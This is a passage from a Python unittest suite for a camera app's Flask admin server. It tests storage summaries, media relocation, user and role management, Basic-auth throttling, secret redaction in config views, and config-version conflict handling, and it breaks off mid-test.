        os.makedirs(os.path.join(media_dir, "photos", "cam1", "2026-11-01"))
        os.makedirs(os.path.join(media_dir, "photos", "cam2"))
        os.symlink(os.path.join(media_dir, "photos"), os.path.join(work_dir, "photos"))
        for path, size in [
            ("photos/cam1/2026-11-01/a.jpg", 1000),
            ("photos/cam1/2026-11-01/2026-11-01.mp4", 500),
            ("photos/cam2/b.jpg", 300),
        ]:
            with open(os.path.join(media_dir, path), "wb") as f:
                f.write(b"x" * size)
        with open(os.path.join(work_dir, "cameras.json"), "wb") as f:
            f.write(b"x" * 40)
        self.test_config_data["global"] = {"work_dir": work_dir}
        self.test_config_data["cameras"] = {
            "cam1": {"url": "http://a"},
            "cam2": {"url": "http://b"},
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.get("/api/storage/summary")
        self.assertEqual(response.status_code, 200)
        sizes = {c["name"]: c["bytes"] for c in response.json["cameras"]}
        self.assertEqual(sizes, {"cam1": 1500, "cam2": 300})
        self.assertEqual(response.json["bytes"], 1840)
        self.assertIn("computed_at", response.json)

        # Served from cache until a refresh is requested.
        with open(os.path.join(media_dir, "photos/cam2/c.jpg"), "wb") as f:
            f.write(b"x" * 200)
        self.assertEqual(self.app.get("/api/storage/summary").json["bytes"], 1840)
        self.app.get("/api/storage/summary?refresh=1")
        self._join_storage_thread()
        self.assertEqual(self.app.get("/api/storage/summary").json["bytes"], 2040)

    def test_storage_summary_reports_computing_while_slow(self):
        work_dir = tempfile.mkdtemp()
        self.test_config_data["global"] = {"work_dir": work_dir}
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        release = threading.Event()
        real_compute = admin_server._compute_storage_summary

        def slow_compute(config):
            release.wait(10)
            return real_compute(config)

        with patch.object(
            admin_server, "_compute_storage_summary", side_effect=slow_compute
        ), patch.object(admin_server, "STORAGE_SUMMARY_INITIAL_WAIT_S", 0):
            response = self.app.get("/api/storage/summary")
        self.assertEqual(response.status_code, 202)
        self.assertTrue(response.json["computing"])
        release.set()
        self._join_storage_thread()
        self.assertEqual(self.app.get("/api/storage/summary").status_code, 200)

    def test_storage_summary_includes_new_and_case_changed_camera_dirs(self):
        work_dir = tempfile.mkdtemp()
        os.makedirs(os.path.join(work_dir, "photos", "new-cam"))
        with open(os.path.join(work_dir, "photos", "new-cam", "frame.jpg"), "wb") as f:
            f.write(b"x" * 512)
        self.test_config_data["global"] = {
            "work_dir": work_dir,
            "storage_management": {"enabled": True, "camera_max_size_GB": 5},
        }
        self.test_config_data["cameras"] = {
            "New-Cam": {"url": "http://localhost"},
            "Empty-Cam": {"url": "http://localhost/empty"},
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.get("/api/storage/summary")

        self.assertEqual(response.status_code, 200)
        self.assertEqual(len(response.json["cameras"]), 2)
        cameras = {camera["name"]: camera for camera in response.json["cameras"]}
        self.assertEqual(cameras["New-Cam"]["bytes"], 512)
        self.assertIn(
            os.path.join(work_dir, "photos", "new-cam"),
            cameras["New-Cam"]["media_dirs"],
        )
        self.assertEqual(cameras["Empty-Cam"]["bytes"], 0)

    def test_storage_summary_reports_effective_camera_limit_under_global_cap(self):
        work_dir = tempfile.mkdtemp()
        self.test_config_data["global"] = {
            "work_dir": work_dir,
            "storage_management": {
                "enabled": True,
                "work_dir_max_size_GB": 10,
                "camera_max_size_GB": 20,
            },
        }
        self.test_config_data["cameras"] = {
            "cam1": {"url": "http://localhost", "work_dir_max_size_GB": 15}
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.get("/api/storage/summary")

        self.assertEqual(response.status_code, 200)
        camera = response.json["cameras"][0]
        self.assertEqual(camera["limit_GB"], 15)
        self.assertEqual(camera["effective_limit_GB"], 10)

    def test_media_location_preview_and_relocate(self):
        work_dir = tempfile.mkdtemp()
        photo_path = os.path.join(work_dir, "photos", "cam1", "frame.jpg")
        os.makedirs(os.path.dirname(photo_path))
        with open(photo_path, "wb") as f:
            f.write(b"x" * 100)
        media_dir = tempfile.mkdtemp()
        self.test_config_data["global"] = {"work_dir": work_dir}
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        status = self.app.get("/api/storage/media_location")
        self.assertEqual(status.status_code, 200)
        self.assertIsNone(status.json["media_dir"])
        self.assertFalse(status.json["dirs"]["photos"]["is_symlink"])

        preview = self.app.post(
            "/api/storage/media_location",
            data=json.dumps({"media_dir": media_dir, "dry_run": True}),
            content_type="application/json",
        )
        self.assertEqual(preview.status_code, 200)
        self.assertTrue(preview.json["ok"])
        self.assertTrue(os.path.isfile(photo_path))
        self.assertFalse(os.path.islink(os.path.join(work_dir, "photos")))

        relocate = self.app.post(
            "/api/storage/media_location",
            data=json.dumps({"media_dir": media_dir}),
            content_type="application/json",
        )
        self.assertEqual(relocate.status_code, 200)
        self.assertTrue(relocate.json["relocation"]["ok"])
        self.assertTrue(os.path.islink(os.path.join(work_dir, "photos")))
        self.assertTrue(
            os.path.isfile(os.path.join(media_dir, "photos", "cam1", "frame.jpg"))
        )

        with open(self.temp_config_file.name) as f:
            saved = yaml.safe_load(f)
        self.assertEqual(saved["global"]["media_dir"], media_dir)

    def test_media_location_requires_superadmin_when_auth_enabled(self):
        work_dir = tempfile.mkdtemp()
        self.test_config_data["global"] = {"work_dir": work_dir}
        self.test_config_data["users"] = {
            "root": {
                "role": "superadmin",
                "password_hash": hash_password("rootpw"),
            },
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": [],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        media_dir = tempfile.mkdtemp()
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")
        denied = self.app.post(
            "/api/storage/media_location",
            data=json.dumps({"media_dir": media_dir, "dry_run": True}),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )
        self.assertEqual(denied.status_code, 403)

        root_token = base64.b64encode(b"root:rootpw").decode("ascii")
        allowed = self.app.post(
            "/api/storage/media_location",
            data=json.dumps({"media_dir": media_dir, "dry_run": True}),
            content_type="application/json",
            headers={"Authorization": f"Basic {root_token}"},
        )
        self.assertEqual(allowed.status_code, 200)

    def test_user_management_crud(self):
        self.test_config_data["cameras"]["cam1"]["ptz"] = {"enabled": True}
        self.test_config_data["cameras"]["fixed-cam"] = {"url": "http://fixed"}
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        create = self.app.post(
            "/api/users",
            data=json.dumps(
                {
                    "username": "operator",
                    "password": "secret",
                    "role": "operator",
                    "disabled": False,
                    "ptz_access": "manual",
                    "ptz_cameras": ["cam1", "fixed-cam"],
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(create.status_code, 200)

        listed = self.app.get("/api/users")
        self.assertEqual(listed.status_code, 200)
        self.assertEqual(listed.json["users"][0]["username"], "operator")
        self.assertTrue(listed.json["users"][0]["has_password"])
        self.assertEqual(listed.json["users"][0]["ptz_access"], "manual")
        self.assertEqual(listed.json["users"][0]["ptz_cameras"], ["cam1"])
        self.assertEqual(listed.json["cameras"], ["cam1"])

        delete = self.app.delete("/api/users/operator")
        self.assertEqual(delete.status_code, 200)
        listed_again = self.app.get("/api/users")
        self.assertEqual(listed_again.json["users"], [])

    def test_cannot_delete_last_superadmin(self):
        ensure_default_admin_user(self.temp_config_file.name)

        response = self.app.delete("/api/users/admin")

        self.assertEqual(response.status_code, 400)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertIn("admin", updated_data_yaml["users"])

    def test_can_delete_superadmin_when_another_one_remains(self):
        ensure_default_admin_user(self.temp_config_file.name)
        self.app.post(
            "/api/users",
            data=json.dumps(
                {
                    "username": "root2",
                    "password": "secretsecret",
                    "role": "superadmin",
                }
            ),
            content_type="application/json",
        )

        response = self.app.delete("/api/users/admin")

        self.assertEqual(response.status_code, 200)

    def test_cannot_demote_last_superadmin(self):
        ensure_default_admin_user(self.temp_config_file.name)

        response = self.app.post(
            "/api/users",
            data=json.dumps({"username": "admin", "role": "admin"}),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 400)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(updated_data_yaml["users"]["admin"]["role"], "superadmin")

    def test_list_users_only_returns_ptz_capable_cameras(self):
        self.test_config_data["cameras"] = {
            "fixed-cam": {"url": "http://fixed"},
            "ptz-cam": {"url": "http://ptz", "ptz": {"enabled": True}},
            "disabled-ptz": {"url": "http://off", "ptz": {"enabled": False}},
            "zoom-cam": {
                "url": "http://zoom",
                "ptz": {"enabled": True, "capabilities": {"pan": False, "tilt": False}},
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        listed = self.app.get("/api/users")

        self.assertEqual(listed.status_code, 200)
        self.assertEqual(listed.json["cameras"], ["ptz-cam", "zoom-cam"])

    def test_list_users_bootstraps_default_admin_user(self):
        listed = self.app.get("/api/users")

        self.assertEqual(listed.status_code, 200)
        self.assertEqual(len(listed.json["users"]), 1)
        self.assertEqual(listed.json["users"][0]["username"], "admin")
        self.assertEqual(listed.json["users"][0]["role"], "superadmin")
        self.assertTrue(listed.json["users"][0]["has_password"])

        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertIn("admin", updated_data_yaml["users"])
        self.assertNotIn("password", updated_data_yaml["users"]["admin"])
        self.assertIn("password_hash", updated_data_yaml["users"]["admin"])

    def test_default_admin_bootstrap_falls_back_when_atomic_replace_is_busy(self):
        def busy_replace(src, dst):
            raise OSError(errno.EBUSY, "Device or resource busy")

        with patch("fenetre.auth.os.replace", side_effect=busy_replace):
            created = ensure_default_admin_user(self.temp_config_file.name)

        self.assertTrue(created)
        self.assertFalse(os.path.exists(f"{self.temp_config_file.name}.tmp"))
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertIn("admin", updated_data_yaml["users"])
        self.assertTrue(
            authenticate_config_user(self.temp_config_file.name, "admin", "admin")
        )

    def test_default_admin_bootstrap_does_not_restore_removed_admin(self):
        self.test_config_data["users"] = {}
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        created = ensure_default_admin_user(self.temp_config_file.name)

        self.assertFalse(created)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(updated_data_yaml["users"], {})

    def test_reset_admin_user_restores_admin_manually(self):
        self.test_config_data["users"] = {}
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        reset_admin_user(self.temp_config_file.name, "manual-reset")

        self.assertTrue(
            authenticate_config_user(
                self.temp_config_file.name, "admin", "manual-reset"
            )
        )
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertIn("admin", updated_data_yaml["users"])
        self.assertEqual(updated_data_yaml["users"]["admin"]["role"], "superadmin")

    def test_superadmin_is_required_to_manage_users_after_bootstrap(self):
        self.test_config_data["users"] = {
            "root": {
                "role": "superadmin",
                "password_hash": hash_password("rootpw"),
            },
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")
        denied = self.app.post(
            "/api/users",
            data=json.dumps({"username": "operator", "role": "operator"}),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )
        self.assertEqual(denied.status_code, 403)

        root_token = base64.b64encode(b"root:rootpw").decode("ascii")
        allowed = self.app.post(
            "/api/users",
            data=json.dumps({"username": "operator", "role": "operator"}),
            content_type="application/json",
            headers={"Authorization": f"Basic {root_token}"},
        )
        self.assertEqual(allowed.status_code, 200)

    def test_non_superadmin_cannot_change_another_users_password(self):
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "admin",
                "ptz_cameras": [],
            },
            "operator": {
                "role": "operator",
                "password_hash": hash_password("oldpw"),
                "ptz_access": "presets",
                "ptz_cameras": [],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")
        denied = self.app.post(
            "/api/users",
            data=json.dumps(
                {
                    "username": "operator",
                    "password": "new-secret",
                    "role": "operator",
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(denied.status_code, 403)
        self.assertTrue(
            authenticate_config_user_record(
                self.temp_config_file.name, "operator", "oldpw"
            )
        )

    def test_current_admin_can_change_own_password(self):
        self.test_config_data["users"] = {
            "admin": {
                "role": "superadmin",
                "password_hash": hash_password("old-secret"),
                "ptz_access": "admin",
                "ptz_cameras": [],
            }
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        token = base64.b64encode(b"admin:old-secret").decode("ascii")
        changed = self.app.post(
            "/api/users/password",
            data=json.dumps(
                {
                    "current_password": "old-secret",
                    "new_password": "new-secret",
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {token}"},
        )

        self.assertEqual(changed.status_code, 200)
        self.assertFalse(
            authenticate_config_user_record(
                self.temp_config_file.name, "admin", "old-secret"
            )
        )
        self.assertTrue(
            authenticate_config_user_record(
                self.temp_config_file.name, "admin", "new-secret"
            )
        )

    def test_ptz_lock_endpoint_updates_runtime_lock(self):
        response = self.app.post(
            "/api/ptz/lock",
            data=json.dumps(
                {
                    "camera": "cam1",
                    "locked": True,
                    "reason": "Launch framing",
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["lock"]["locked"])
        self.assertEqual(response.json["lock"]["reason"], "Launch framing")

    def test_admin_role_cannot_lock_unassigned_camera(self):
        self.test_config_data["cameras"]["cam2"] = {"url": "http://localhost/cam2"}
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        assigned = self.app.post(
            "/api/ptz/lock",
            data=json.dumps({"camera": "cam1", "locked": True}),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )
        self.assertEqual(assigned.status_code, 200)

        unassigned = self.app.post(
            "/api/ptz/lock",
            data=json.dumps({"camera": "cam2", "locked": True}),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )
        self.assertEqual(unassigned.status_code, 403)

    def test_admin_role_can_dry_run_image_profile_on_unassigned_camera(self):
        self.test_config_data["cameras"]["cam1"]["image_profiles"] = {
            "enabled": True,
            "host": "camera.local",
            "profiles": {
                "launch": {
                    "actions": [{"url": "http://{host}/image/launch", "method": "POST"}]
                }
            },
        }
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": [],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        dry_run = self.app.post(
            "/api/camera/image_profile",
            data=json.dumps({"camera": "cam1", "profile": "launch", "dry_run": True}),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )
        self.assertEqual(dry_run.status_code, 200)

        real_run = self.app.post(
            "/api/camera/image_profile",
            data=json.dumps({"camera": "cam1", "profile": "launch", "dry_run": False}),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )
        self.assertEqual(real_run.status_code, 403)

    def test_admin_auth_requires_basic_credentials(self):
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        unauthenticated = self.app.get("/config")
        self.assertEqual(unauthenticated.status_code, 401)
        self.assertIn("Basic", unauthenticated.headers["WWW-Authenticate"])

        bad_token = base64.b64encode(b"admin:wrong").decode("ascii")
        bad = self.app.get("/config", headers={"Authorization": f"Basic {bad_token}"})
        self.assertEqual(bad.status_code, 401)

        good_token = base64.b64encode(b"admin:admin").decode("ascii")
        good = self.app.get("/config", headers={"Authorization": f"Basic {good_token}"})
        self.assertEqual(good.status_code, 200)

    def test_admin_login_is_throttled_after_repeated_failures(self):
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        bad_token = base64.b64encode(b"admin:wrong").decode("ascii")

        for _ in range(10):
            response = self.app.get(
                "/config", headers={"Authorization": f"Basic {bad_token}"}
            )
            self.assertEqual(response.status_code, 401)

        throttled = self.app.get(
            "/config", headers={"Authorization": f"Basic {bad_token}"}
        )
        self.assertEqual(throttled.status_code, 429)

        # The correct password is also throttled once the limit is hit for
        # this username -- the point is to slow down a guesser, not to only
        # block guesses that happen to keep missing.
        good_token = base64.b64encode(b"admin:admin").decode("ascii")
        still_throttled = self.app.get(
            "/config", headers={"Authorization": f"Basic {good_token}"}
        )
        self.assertEqual(still_throttled.status_code, 429)

    def test_admin_auth_uses_changed_config_password(self):
        ensure_default_admin_user(self.temp_config_file.name)
        change = self.app.post(
            "/api/users",
            data=json.dumps(
                {
                    "username": "admin",
                    "password": "changed",
                    "role": "superadmin",
                    "disabled": False,
                    "ptz_access": "admin",
                    "ptz_cameras": [],
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(change.status_code, 200)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        old_token = base64.b64encode(b"admin:admin").decode("ascii")
        old_response = self.app.get(
            "/config", headers={"Authorization": f"Basic {old_token}"}
        )
        self.assertEqual(old_response.status_code, 401)

        new_token = base64.b64encode(b"admin:changed").decode("ascii")
        new_response = self.app.get(
            "/config", headers={"Authorization": f"Basic {new_token}"}
        )
        self.assertEqual(new_response.status_code, 200)
        self.assertTrue(
            authenticate_config_user(self.temp_config_file.name, "admin", "changed")
        )

    def test_admin_auth_accepts_superuser_role_alias(self):
        self.test_config_data["users"] = {
            "normal": {
                "role": "superuser",
                "password_hash": hash_password("secret"),
                "ptz_access": "admin",
                "ptz_cameras": [],
            }
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        token = base64.b64encode(b"normal:secret").decode("ascii")
        response = self.app.get("/config", headers={"Authorization": f"Basic {token}"})

        self.assertEqual(response.status_code, 200)
        self.assertTrue(
            authenticate_config_user(self.temp_config_file.name, "normal", "secret")
        )
        user = authenticate_config_user_record(
            self.temp_config_file.name, "normal", "secret"
        )
        self.assertEqual(user["role"], "superadmin")

    def test_update_config_invalid_json(self):
        invalid_json_string = '{"global": {"setting": "value"}, "broken": [1,2,'
        response = self.app.put(
            "/config", data=invalid_json_string, content_type="application/json"
        )
        self.assertEqual(response.status_code, 400)
        self.assertIn("Invalid JSON format in request body", response.json["error"])

    def test_update_config_empty_body(self):
        response = self.app.put("/config", data="", content_type="application/json")
        self.assertEqual(response.status_code, 400)
        self.assertIn(
            "Invalid JSON format in request body or empty body.", response.json["error"]
        )

    def test_update_config_not_dict_root_json(self):
        invalid_json_list = json.dumps(["item1", "item2"])
        response = self.app.put(
            "/config", data=invalid_json_list, content_type="application/json"
        )
        self.assertEqual(response.status_code, 400)
        self.assertIn(
            "Root element of the configuration must be a dictionary",
            response.json["error"],
        )

    def test_update_config_wrong_content_type(self):
        new_config_data_json = {"global": {"setting": "new_value"}}
        response = self.app.put(
            "/config", data=json.dumps(new_config_data_json), content_type="text/plain"
        )
        self.assertEqual(response.status_code, 415)
        self.assertIn("Request body must be JSON", response.json["error"])

    def test_get_config_includes_config_version(self):
        response = self.app.get("/config")
        self.assertEqual(response.status_code, 200)
        self.assertIsNotNone(response.json.get("config_version"))

    def test_get_config_superadmin_sees_everything_unfiltered(self):
        self.test_config_data["global"] = {
            "setting": "value",
            "mqtt": {"password": "secret-mqtt-pw"},
        }
        self.test_config_data["cameras"]["cam2"] = {
            "url": "http://otherhost",
            "ptz": {"password": "secret-ptz-pw"},
        }
        self.test_config_data["users"] = {
            "root": {
                "role": "superadmin",
                "password_hash": hash_password("rootpw"),
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        root_token = base64.b64encode(b"root:rootpw").decode("ascii")
        response = self.app.get(
            "/config", headers={"Authorization": f"Basic {root_token}"}
        )
        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["can_edit_full_config"])
        self.assertIn("cam2", response.json["config"]["cameras"])
        self.assertEqual(
            response.json["config"]["cameras"]["cam2"]["ptz"]["password"],
            "secret-ptz-pw",
        )
        self.assertEqual(
            response.json["config"]["global"]["mqtt"]["password"], "secret-mqtt-pw"
        )
        self.assertIn("users", response.json["config"])

    def test_get_config_scopes_cameras_and_redacts_secrets_for_admin_role(self):
        self.test_config_data["global"] = {
            "setting": "value",
            "mqtt": {"password": "secret-mqtt-pw"},
        }
        self.test_config_data["cameras"]["cam1"]["ptz"] = {
            "password": "assigned-cam-pw"
        }
        self.test_config_data["cameras"]["cam2"] = {
            "url": "http://otherhost",
            "ptz": {"password": "other-cam-pw"},
        }
        self.test_config_data["users"] = {
            "root": {
                "role": "superadmin",
                "password_hash": hash_password("rootpw"),
            },
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")
        response = self.app.get(
            "/config", headers={"Authorization": f"Basic {admin_token}"}
        )
        self.assertEqual(response.status_code, 200)
        self.assertFalse(response.json["can_edit_full_config"])
        config = response.json["config"]
        # Assigned camera stays fully visible (including credentials) so it
        # can still be edited via the scoped camera endpoints.
        self.assertEqual(
            config["cameras"]["cam1"]["ptz"]["password"], "assigned-cam-pw"
        )
        # Cameras not assigned to this admin are excluded entirely.
        self.assertNotIn("cam2", config["cameras"])
        # No users block, and other sections have credential-shaped fields
        # redacted rather than being dropped wholesale.
        self.assertNotIn("users", config)
        self.assertEqual(config["global"]["setting"], "value")
        self.assertNotEqual(config["global"]["mqtt"]["password"], "secret-mqtt-pw")

    def test_update_config_accepts_matching_config_version(self):
        current_version = self.app.get("/config").json["config_version"]
        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "config_version": current_version,
                    "config": {
                        "global": {"setting": "new_value"},
                        "cameras": {"cam1": {"url": "http://localhost"}},
                    },
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(updated_data_yaml["global"]["setting"], "new_value")

    def test_update_config_rejects_stale_config_version(self):
        stale_version = self.app.get("/config").json["config_version"]

        # Simulate a concurrent save (e.g. a PTZ preset edit from another
        # admin tab) landing on disk after this client's snapshot was taken.
        concurrent_data = dict(self.test_config_data)
        concurrent_data["cameras"] = {
            "cam1": {
                "url": "http://localhost",
                "ptz": {"enabled": True, "presets": [{"id": "1", "name": "Home"}]},
            }
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(concurrent_data, f)

        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "config_version": stale_version,
                    "config": {
                        "global": {"setting": "new_value_from_stale_form"},
                        "cameras": {"cam1": {"url": "http://localhost"}},
                    },
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 409)
        self.assertTrue(response.json.get("conflict"))
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        # The concurrent preset save must survive; the stale PUT must not
        # have overwritten config.yaml at all.
        self.assertEqual(
            updated_data_yaml["cameras"]["cam1"]["ptz"]["presets"],
            [{"id": "1", "name": "Home"}],
        )
        self.assertEqual(updated_data_yaml["global"]["setting"], "value")

    def test_update_config_without_config_version_is_not_blocked(self):
        # Backward compatibility: callers that don't send config_version
        # (or older cached admin pages) keep working as before.
        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "global": {"setting": "new_value"},
                    "cameras": {"cam1": {"url": "http://localhost"}},
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)

    def test_update_config_preserves_users_when_omitted(self):
        self.test_config_data["users"] = {
            "operator": {
                "role": "operator",
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
                "password_hash": "hash",
            }
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "global": {"setting": "new_value"},
                    "cameras": {"cam1": {"url": "http://localhost"}},
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertIn("users", updated_data_yaml)
        self.assertEqual(
            updated_data_yaml["users"]["operator"]["ptz_cameras"], ["cam1"]
        )

    def test_update_config_preserves_users_when_submitted_users_are_stale(self):
        self.test_config_data["users"] = {
            "operator": {
                "role": "operator",
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
                "password_hash": "hash",
            }
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "global": {"setting": "new_value"},
                    "cameras": {"cam1": {"url": "http://localhost"}},
                    "users": {},
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertIn("operator", updated_data_yaml["users"])
        self.assertEqual(
            updated_data_yaml["users"]["operator"]["password_hash"], "hash"
        )
        self.assertEqual(
            updated_data_yaml["users"]["operator"]["ptz_cameras"], ["cam1"]
        )

    def test_update_config_preserves_user_settings_from_stale_form(self):
        self.test_config_data["users"] = {
            "operator": {
                "role": "operator",
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
                "password_hash": "hash",
            },
            "viewer": {
                "role": "viewer",
                "ptz_access": "none",
                "ptz_cameras": [],
                "password_hash": "viewer-hash",
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "global": {"setting": "new_value"},
                    "cameras": {"cam1": {"url": "http://localhost"}},
                    "users": {
                        "operator": {
                            "role": "admin",
                            "ptz_access": "none",
                            "ptz_cameras": [],
                            "disabled": True,
                        }
                    },
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(updated_data_yaml["users"]["operator"]["role"], "operator")
        self.assertEqual(updated_data_yaml["users"]["operator"]["ptz_access"], "manual")
        self.assertEqual(
            updated_data_yaml["users"]["operator"]["ptz_cameras"], ["cam1"]
        )
        self.assertNotIn("disabled", updated_data_yaml["users"]["operator"])
        self.assertEqual(
            updated_data_yaml["users"]["operator"]["password_hash"], "hash"
        )
        self.assertIn("viewer", updated_data_yaml["users"])

    def test_update_config_removes_deleted_camera_from_user_access(self):
        self.test_config_data["users"] = {
            "operator": {
                "role": "operator",
                "ptz_access": "manual",
                "ptz_cameras": ["cam1", "missing-cam"],
                "password_hash": "hash",
            }
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/config",
            data=json.dumps({"global": {"setting": "value"}, "cameras": {}}),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        self.assertEqual(
            response.json["user_camera_access_removed"],
            {"operator": ["cam1", "missing-cam"]},
        )
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(updated_data_yaml["users"]["operator"]["ptz_cameras"], [])

    def test_update_config_cannot_inject_new_superadmin_user(self):
        self.test_config_data["users"] = {
            "root": {
                "role": "superadmin",
                "password_hash": hash_password("rootpw"),
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        # Only a superadmin may PUT the whole config at all (see
        # test_admin_role_cannot_save_full_config_via_put); this test
        # exercises _merge_persistent_users' own defense-in-depth rejection
        # of a users block trying to sneak in a new, unmanaged account.
        root_token = base64.b64encode(b"root:rootpw").decode("ascii")
        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "global": self.test_config_data["global"],
                    "cameras": self.test_config_data["cameras"],
                    "users": {
                        "root": {
                            "role": "superadmin",
